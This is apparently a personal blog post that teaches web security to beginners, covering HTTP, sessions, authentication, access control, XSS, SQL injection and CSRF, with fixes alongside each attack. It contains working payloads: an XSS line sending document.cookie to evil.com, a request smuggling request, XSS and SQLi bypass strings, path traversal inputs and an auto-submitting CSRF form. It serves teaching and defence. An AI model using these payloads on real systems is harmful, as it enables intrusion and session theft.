---
locale: en
title: Web Security, from Zero
description: A thank-you to my security teacher and a guide for people who are just starting out.
publishedAt: 2026-12-22
draft: false
featured: false
tags: [security, web, penetration testing]
---

#### Introduction

To begin with, this text is a thank-you to my security teacher. The web is a hard subject to pick up from scratch, because there is a lot going on in the browser and in the protocol we use every day without ever stopping to look. If you're just starting out, don't worry, one thing leads to the next.

---

#### Key Concepts

**Vulnerability**: A bug that breaks a security guarantee and lets an attacker do something malicious.

**Exploit**: The steps or the code that take advantage of a vulnerability to gain something concrete.

**CIA Triad**: Confidentiality, integrity and availability, the three guarantees a vulnerability can break.

**Cookie**: A value the server hands to the browser, which comes back automatically in later requests.

**Session Token**: An identifier that proves possession of a session. Whoever has it is treated as its owner.

**Same-Origin Policy**: Browser rules that stop one origin (scheme, host and port) from reading another's data.

**IDOR**: A flaw where the server hands over an object by its identifier without checking that it belongs to whoever asked.

**XSS**: An injection where the victim's browser executes as code something that should have been just data.

**SQL Injection**: An injection where user input becomes part of the database query.

**CSRF**: An attack where the authenticated victim's browser sends a request they never meant to make.

## The Beginning

Before going off and breaking anything, there is a question that sounds silly: what is a secure system? "Secure" on its own doesn't say much; the answer is always _secure against what?_ The focus here is on flaws in the software itself, and the rest of the vocabulary (vulnerability, exploit, CIA) is up there. With that in hand, we can get started.

## The Foundation of Everything

Every flaw that comes later lives on top of HTTP, so it is worth understanding it first. It is a question-and-answer conversation, in text, with one detail that changes everything: it **remembers nothing**. Each request arrives as if it were the first.

### The Message

- 2.1.1: A request has a line with the method, path and version, then the headers, a blank line and, sometimes, a body.

```http
POST /login.php HTTP/1.1
Host: vulnbank.com.br
Content-Type: application/x-www-form-urlencoded
Content-Length: 25

login=hfa&password=112233
```

```http
HTTP/1.1 200 OK
Set-Cookie: PHPSESSID=d78b6f30225cdc811adfe8d4e7c9fd34
Content-Length: 13

Welcome, HFA!
```

- 2.1.2: From then on the browser sends that value back on its own, in `Cookie: PHPSESSID=...`. That is how the server "remembers" you.
- 2.1.3: `GET` should not change anything on the server. `POST`, `PUT` and `DELETE` do, although repeating a `PUT` or a `DELETE` does not change the result. A money transfer done with `GET` is asking for trouble.
- 2.1.4: In responses, `401` means "I don't know who you are" and `403` means "I know who you are, and you can't".
- 2.1.5: On redirects, `301`, `302` and `303` make the browser switch `POST` to `GET`, while `307` and `308` keep the method and body.

### What Comes from the Client

- 2.2.1: Everything can be a lie, headers included. `Host` can poison a password reset link, `Referer` can go missing or be forged, and `X-Forwarded-For` accepts whatever IP you write. A proxy such as `Burp Suite` makes this very clear.
- 2.2.2: A URL is not always read the same way. The standard browsers follow and the one used by many servers do not agree on every input, and encoding can come in several layers. That is why URL blocklists are so hard to get right.
- 2.2.3: The body length can come from `Content-Length` or from `Transfer-Encoding`. If the proxy and the server disagree on which one counts, the leftover bytes become the start of someone else's request. This is `Request Smuggling`, and the reused connection is what makes it possible.
- 2.2.4: The fight between `Content-Length` and `Transfer-Encoding` comes in three flavours: `CL.TE`, `TE.CL` and `TE.TE`, where one side is fooled by an obfuscated header. `HTTP/2` ends the ambiguity, but it comes back if the proxy translates the request to HTTP/1.1 along the way.
- 2.2.5: A value of yours that ends up in a header without `CR` and `LF` being filtered lets you create headers and even a whole new response body. This is `Header Injection`.

```http
POST / HTTP/1.1
Host: victim.example
Content-Length: 6
Transfer-Encoding: chunked

0

G
```

If the proxy believes `Content-Length` and the server believes `Transfer-Encoding`, the `G` is left over and sticks to the start of the next request.

### The Browser's Boundaries

- 2.3.1: The `Same-Origin Policy` stops one origin from reading another's data.
- 2.3.2: `CORS` is the official way to loosen it, letting a specific origin read the response. On a simple request it does not stop the sending, only the reading. And a server that reflects any `Origin` with credentials has, in practice, switched the protection off.
- 2.3.3: `CSP` limits where scripts can come from, but it loses much of its strength with `'unsafe-inline'` or overly permissive hosts.
- 2.3.4: An origin is the triple `(scheme, host, port)`. `http` and `https` are different origins, the path does not count, and navigating another window is allowed even without being able to read it.
- 2.3.5: For two origins to talk there is `postMessage`, but the receiver has to compare `event.origin` for equality. An `indexOf(".example.com")` accepts `www.example.com.attacker.com`.
- 2.3.6: In `CORS`, `PUT`, `DELETE`, JSON or a custom header first trigger a `preflight` `OPTIONS`. Accepting `Origin: null` is dangerous, because a sandboxed iframe produces that value.
- 2.3.7: In a `CSP`, also check whether `base-uri` or `object-src` is missing, and whether any allowed host has a `JSONP` endpoint, which executes whatever you ask for. A per-response `nonce` is much better than `'unsafe-inline'`.

## Who Are You?

The application needs to know who is on the other side and what that person is allowed to do. They look like the same question, but they are not.

### Session

- 3.1.1: The session token does not prove who you are, only that you **have** the token. If someone steals or guesses it, to the server that person is you. That is why it comes from a cryptographically secure generator, with at least 128 bits. User data in Base64, sequential numbers or the current time will not do.
- 3.1.2: Cookie attributes close specific doors: `Secure` only lets it travel over HTTPS, `HttpOnly` hides it from JavaScript, `SameSite` controls whether it is sent from other sites and `Domain` opens it up to subdomains. `Path` isolates nothing.
- 3.1.3: In `Session Fixation` the attacker does not steal your token, they give you one. You log in, the site does not change the identifier and that's it, they are logged in as you. The fix is one line:

```php
if (password_matches($login, $password)) {
    session_start();
    session_regenerate_id(); // the pre-login ID stops being valid
    $_SESSION['authenticated'] = true;
}
```
- 3.1.4: `Secure` and `HttpOnly` protect against reading, not against overwriting. A compromised subdomain can plant a cookie with the same name, which is `Cookie Tossing`. The `__Host-` prefix closes this, by requiring `Secure`, `Path=/` and no `Domain`.
- 3.1.5: Changing the password should also end the other sessions, otherwise whoever was already inside stays there.

### Authentication

- 3.2.1: If the site reacts differently to a user that exists and one that does not, it is handing out its user list. This goes for the error message, lockout, CAPTCHA and even response time, when the password hash is only computed if the user exists.
- 3.2.2: Brute force can be many passwords against a single login, or one common password against many logins, which is `Password Spraying` and slips under account lockout. A limit tied only to the session is worthless, you just throw the cookie away.
- 3.2.3: `MFA` does not make the password harder to guess, it reduces the damage when someone does guess it. And it is the server that checks the second factor, on every authenticated route.
- 3.2.4: Passwords are stored with `bcrypt` or `Argon2` and a salt per user. Logout has to kill the session on the server. A recovery token is single-use, expires quickly and is bound to the user.
- 3.2.5: With `JWT`, the token is only worth as much as the verification: without checking the signature and the algorithm, anyone can write that they are an admin. In `OAuth`, the sensitive point is the redirect destination.
- 3.2.6: If the MFA code has 6 digits and there is no limit on attempts, it is just brute force. And if the response says `"success": false`, changing it to `true` in the proxy must achieve nothing.
- 3.2.7: If the reset link is built from the request's `Host`, the attacker requests the reset on the victim's behalf and the victim receives a valid token pointing at the attacker's site.
- 3.2.8: In attacks on `JWT`, it is worth testing `alg: none`, swapping `RS256` for `HS256` using the public key as the secret, a weak secret and the `kid` field used unfiltered in a path or query.
- 3.2.9: In `OAuth`, a `redirect_uri` validated by prefix hands the code to the attacker, and a missing `state` opens up a CSRF on the login itself.

## Access Control

- 3.3.1: You are logged in and the URL shows the ID of your grade. What if you change the number? If someone else's grade comes back, that is `IDOR`. The bug is a comparison that does not exist:

```python
@app.route("/grades/<id>")
def view_grade(id):
    grade = db.query("SELECT * FROM grades WHERE id = ?", id)
    if grade.student_id != session["user_id"] and not is_admin(session):
        abort(403)  # without this check, any ID works
    return render(grade)
```

- 3.3.2: Swapping the number for a UUID only makes it harder to guess. And the flaw applies to reading, editing and deleting.
- 3.3.3: Even worse is when a form accepts any field and you send `role=admin`. The same goes for an administrative route that the interface merely hides.
- 3.3.4: When the user can tamper with a file path, you get `Path Traversal`, with things like `../../etc/passwd`. If that path goes into an `include`, it is `Local File Inclusion`.
- 3.3.5: Check every identifier in the request. It is possible to check the `order_id` properly and forget the `invoice_id` that goes along with it.
- 3.3.6: Other common holes: protecting `GET /admin/users` and forgetting the `POST`, or checking the role on the first step of a flow and not on the last.
- 3.3.7: A filter that strips `../` only once is fooled by `....//`, and encoding it as `%2e%2e%2f` (or twice) also gets through. The right way is to resolve the final path and **then** check that it is still inside the allowed folder.
- 3.3.8: From `Local File Inclusion` you can get to code execution: the attacker sends PHP in the `User-Agent`, it ends up in the log, and they `include` the log.

## Breaking the Application

This is where it gets interesting. The next three flaws come from trust in the wrong place, or from mixing data with commands.

### XSS

- 4.1.1: You search for a term and the page replies "you searched for: ...". If you search for `<b>test</b>` and it shows up in bold, the site is not separating data from code. From there to this is one step:

```html
<script>window.location="https://evil.com/a.php?c="+document.cookie</script>
```

- 4.1.2: It can be `Reflected` (it travels in a link the victim has to click), `Stored` (it is saved and hits everyone who opens the page) or `DOM-based` (the page's JavaScript reads something such as the URL and writes it somewhere dangerous). In the last one, if the payload sits after the `#`, the server never even sees it.
- 4.1.3: The defense depends on the context. HTML body, attribute, JavaScript string and URL each call for a different encoding, applied on **output**. A regex filter does not reproduce the browser's parser, and even a sanitizer can fall to `Mutation XSS`, when the browser rewrites something that looked safe.
- 4.1.4: The problem is not the alert box. `HttpOnly` prevents reading the cookie, but the script can still make requests as the victim.

- 4.1.5: In practice, the payload changes with where you land:

```text
HTML body     <img src=x onerror=alert(1)>
attribute     " onmouseover="alert(1)
JS string     ";alert(1);//
URL (href)    javascript:alert(1)
```

- 4.1.6: To test, send a unique marker with `<>'"` and see what comes back unencoded and in which context. For DOM-based, follow the data through the JavaScript, from the source (`location.hash`, `postMessage`) to the sink (`innerHTML`, `eval`).

```
Fun fact: Samy Kamkar's worm, a stored XSS in a MySpace profile, spread to more than a million profiles in about a day.
```

### SQL Injection

- 4.2.1: If the login query is built by gluing text together, typing `administrator'--` as the username closes the string and comments out the password check:

```sql
SELECT * FROM users WHERE username = 'administrator'--' AND password = ''
```

- 4.2.2: With `UNION` you can pull from another table. First you find out the number of columns (with `ORDER BY` or a list of `NULL`s), then which of them accepts text.
- 4.2.3: With no result on screen, what is left is `Blind`: ask about one character at a time and watch the behavior or the response time.
- 4.2.4: The fix is parameterized queries. They protect values, so a table name, column name or `ORDER BY` needs a closed list of options. And an ORM will not save you if it receives a raw query fragment.
- 4.2.5: Input does not only come from forms: headers, cookies and `ORDER BY` also reach the database. In `Second-Order`, the data is stored safely and only breaks when another part of the system glues it into a query.
- 4.2.6: In time-based blind, the question turns into a delay, such as `' AND SLEEP(5)--` in MySQL. And `information_schema` hands over the table and column names.

### CSRF

- 4.3.1: You are logged into your bank and open a malicious site in another tab. It sends this, the browser attaches your cookie and the bank thinks it was you:

```html
<form action="https://bank.com/transfer" method="POST">
  <input type="hidden" name="destination" value="attacker">
  <input type="hidden" name="amount" value="100">
</form>
<script>document.forms[0].submit()</script>
```

- 4.3.2: The fix is an `anti-CSRF token`, unpredictable, bound to the session and checked on the server. `SameSite=Lax` closes many cases, but a `GET` that changes state is still reachable by navigation.
- 4.3.3: If the application has XSS, the token falls with it, because the script reads it straight from the page.
- 4.3.4: The token has to be actually checked. The classic mistakes are accepting the request without the field, or accepting a valid token from any session, including the attacker's.
- 4.3.5: `Lax` is the default in Chrome, but not in every browser. And requiring JSON is not enough if the server accepts the same body as `text/plain`, which a form can send.
- 4.3.6: There is even `Login CSRF`, where the victim is logged into the attacker's account and types their own data there.
- 4.3.7: So you don't forget: in XSS the browser trusts the server, in CSRF the server trusts the browser.

## Conclusion

If there is one thing tying all of this together, it is that almost nothing here is magic. It is the browser doing what it always does, or the server believing something it shouldn't. Once you understand how it works, the attack starts to make sense, and so does the defense. So break things that are yours, fix them, check that the fix holds and only test what you are authorized to test.

> "If I have seen further, it is by standing on the shoulders of giants."
>
> — Isaac Newton

---

## Resources & References:

- [PortSwigger Web Security Academy](https://portswigger.net/web-security)
- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- _The Web Application Hacker's Handbook_, 2nd edition, by Stuttard and Pinto

#### Extra Resources for the Curious

- [OWASP Cheat Sheet Series](https://cheatsheetseries.owasp.org/)
- [HTTP Request Smuggling (PortSwigger)](https://portswigger.net/web-security/request-smuggling)
- [The code of Samy's worm](https://samy.pl/myspace/tech.html)
